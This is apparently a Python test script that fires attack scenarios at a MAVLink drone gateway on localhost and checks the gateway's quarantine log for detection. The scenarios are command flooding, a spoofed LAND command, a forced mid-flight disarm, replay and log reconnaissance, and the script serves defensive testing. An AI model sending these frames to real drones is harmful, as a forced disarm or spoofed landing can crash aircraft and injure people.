#!/usr/bin/env python3
"""Attack scripts against the gateway. For testing our own system only.

  flood      thousands of commands and heartbeats per second
  land       LAND command from a stranger (run it while the drone takes off)
  disarm     forced disarm (run it while the drone flies)
  gps        simulated GPS spoofing: the position jumps (drone simulator only)
  replay     send a captured command again (needs gcs_sim.py --capture)
  recon      ask for the flight logs (seen only by the learned baseline,
             so start mavshield with -b)

With --qlog (the file given to "mavshield -q") the script prints what the
gateway detected.
"""
import argparse
import csv
import os
import socket
import sys
import time

os.environ["MAVLINK20"] = "1"
from pymavlink.dialects.v20 import ardupilotmega as mav  # noqa: E402

SCENARIOS = ("flood", "land", "disarm", "gps", "replay", "recon")


class Attacker:
    """Sends MAVLink frames to the gateway from its own UDP port."""

    def __init__(self, host="127.0.0.1", port=14550, control=("127.0.0.1", 14570),
                 capture=None):
        self.gateway = (host, port)
        self.control = control
        self.capture = capture
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        # pretends to be the ground station
        self.mav = mav.MAVLink(None, srcSystem=255, srcComponent=190)

    def frame(self, msg):
        data = msg.pack(self.mav)
        self.mav.seq = (self.mav.seq + 1) % 256
        return data

    def command(self, cmd, p1=0.0, p2=0.0):
        return self.frame(self.mav.command_long_encode(1, 1, cmd, 0, p1, p2, 0, 0, 0, 0, 0))

    def send(self, data):
        self.sock.sendto(data, self.gateway)

    def flood(self, count=5000, seconds=2.0):
        start = time.monotonic()
        for i in range(count):
            if i % 2:
                self.send(self.command(mav.MAV_CMD_COMPONENT_ARM_DISARM, 0))
            else:
                self.send(self.frame(self.mav.heartbeat_encode(6, 8, 0, 0, 0)))
            ahead = start + seconds * (i + 1) / count - time.monotonic()
            if ahead > 0.002:
                time.sleep(ahead)
        print(f"sent {count} messages in {time.monotonic() - start:.1f} s")

    def land(self):
        self.send(self.command(mav.MAV_CMD_NAV_LAND))

    def disarm(self):
        self.send(self.command(mav.MAV_CMD_COMPONENT_ARM_DISARM, 0, 21196))

    def gps(self):
        self.sock.sendto(b"gps 500", self.control)

    def recon(self):
        for i in range(3):
            self.send(self.frame(self.mav.log_request_list_encode(1, 1, 0, 0xFFFF)))
            self.send(self.frame(self.mav.log_request_data_encode(1, 1, i, 0, 90)))
            time.sleep(0.1)

    def replay(self):
        if not self.capture:
            sys.exit("replay needs --capture FILE (made by gcs_sim.py --capture)")
        with open(self.capture) as f:
            frames = [bytes.fromhex(h) for c, h in map(str.split, f)
                      if int(c) == mav.MAV_CMD_COMPONENT_ARM_DISARM]
        if not frames:
            sys.exit("no arm command captured yet")
        self.send(frames[-1])


EXPECTED = {
    "flood": "RATE_LIMIT",
    "land": "UNKNOWN_SOURCE",
    "disarm": "FORCED_ARM_DISARM",
    "gps": "GPS_JUMP",
    "replay": "REPLAY",
    "recon": "ANOMALY",
}


def parse_reasons(lines):
    return [row["reason"] for row in csv.DictReader(lines)]


def read_reasons(path):
    """Reasons written by the gateway to its quarantine log."""
    try:
        with open(path, newline="") as f:
            return parse_reasons(f)
    except FileNotFoundError:
        sys.exit(f"cannot read {path} (start mavshield with -q {path})")


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("scenario", choices=SCENARIOS)
    ap.add_argument("--host", default="127.0.0.1", help="gateway address")
    ap.add_argument("--port", type=int, default=14550, help="gateway GCS port")
    ap.add_argument("--control-host", default="127.0.0.1", help="drone simulator address")
    ap.add_argument("--capture", help="file written by gcs_sim.py --capture")
    ap.add_argument("--qlog", help="gateway quarantine log, to show the result")
    args = ap.parse_args()

    attacker = Attacker(args.host, args.port, (args.control_host, 14570), args.capture)
    before = len(read_reasons(args.qlog)) if args.qlog else 0

    print(f"attack: {args.scenario}")
    getattr(attacker, args.scenario)()
    expected = EXPECTED[args.scenario]
    print(f"expected: {expected}")

    if args.qlog:
        time.sleep(1.0)
        found = sorted(set(read_reasons(args.qlog)[before:]))
        verdict = "DETECTED" if expected in found else "NOT DETECTED as expected"
        print(f"detected: {', '.join(found) or 'nothing'}  -> {verdict}")


if __name__ == "__main__":
    main()
